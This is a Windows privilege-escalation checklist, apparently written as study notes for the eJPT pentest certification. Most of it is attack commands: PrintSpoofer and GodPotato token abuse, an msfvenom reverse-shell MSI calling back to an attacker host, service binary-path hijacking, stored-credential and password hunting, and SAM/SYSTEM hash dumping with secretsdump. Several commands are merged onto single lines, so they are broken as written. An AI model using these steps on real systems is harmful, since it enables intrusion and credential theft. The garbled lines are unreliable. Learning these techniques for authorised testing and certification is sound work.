# eJPT — Windows Privesc Checklist

Run in order. Check off as you go. Upload and run winpeas first if possible, then work through this manually.

---

## 0. Situational Awareness (do this first)

```powershell
whoami
whoami /all
hostname
systeminfo
ipconfig /all
```

- [ ] Note OS version and patch level — check for known unpatched CVEs
- [ ] Note additional network interfaces — pivot routes?
- [ ] Check privileges in `whoami /all` — `SeImpersonatePrivilege`? → Potato attack

---

## 1. Privileges — Token Impersonation

```powershell
whoami /priv
```

- [ ] `SeImpersonatePrivilege` enabled? → PrintSpoofer or GodPotato
    
    ```powershell
    .\PrintSpoofer.exe -i -c powershell.\GodPotato.exe -cmd "cmd /c whoami"
    ```
    
- [ ] `SeBackupPrivilege` enabled? → read any file including SAM/SYSTEM

---

## 2. AlwaysInstallElevated

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

- [ ] Both return `0x1`? → generate malicious MSI
    
    ```bash
    # On attackermsfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi > shell.msi
    ```
    
    ```powershell
    # On targetmsiexec /quiet /qn /i shell.msi
    ```
    

---

## 3. Unquoted Service Paths

```powershell
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"
```

- [ ] Any path with spaces and no quotes? → place malicious binary at the guessed location
- [ ] Do you have write access to that directory?
    
    ```powershell
    icacls "C:\Program Files\Vulnerable Service"
    ```
    

---

## 4. Weak Service Permissions

```powershell
# Check if you can modify service config
.\accesschk.exe -uwcqv "Authenticated Users" *
.\accesschk.exe -uwcqv "<your username>" *
```

- [ ] Can you change the binary path of a service?
    
    ```powershell
    sc config <service> binpath= "C:\temp\shell.exe"sc stop <service>sc start <service>
    ```
    

---

## 5. Stored Credentials

```powershell
# Saved Windows credentials
cmdkey /list

# Use stored credential
runas /savecred /user:<user> cmd.exe

# Registry — auto-logon passwords
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

# Common config file locations
dir /s /b *pass* *cred* *vnc* *.config 2>nul
findstr /si "password" *.xml *.ini *.txt 2>nul
```

- [ ] Any auto-logon credentials in registry?
- [ ] Any plaintext passwords in config files?

---

## 6. SAM / SYSTEM Dump

If you have admin or SeBackupPrivilege:

```powershell
reg save HKLM\SAM C:\temp\sam
reg save HKLM\SYSTEM C:\temp\system

# Transfer to attacker and extract hashes
impacket-secretsdump -sam sam -system system LOCAL
```

- [ ] Crack hashes → [[07-CREDENTIALS]]
- [ ] Pass-the-hash → [[09-ACTIVE-DIRECTORY]]

---

## 7. Scheduled Tasks

```powershell
schtasks /query /fo LIST /v | findstr /i "task name\|run as\|task to run"
```

- [ ] Any task running as SYSTEM calling a writable script or binary?

---

## 8. Running Services & Processes

```powershell
tasklist /svc
netstat -ano
```

- [ ] Any service running as SYSTEM on localhost only?
- [ ] Known vulnerable software version?

---

## 9. Automated

```powershell
# Upload and run winpeas
.\winpeas.exe

# Or PowerUp
. .\PowerUp.ps1
Invoke-AllChecks
```

- [ ] Focus on red/highlighted findings first
- [ ] Prioritise token privileges, AlwaysInstallElevated, unquoted paths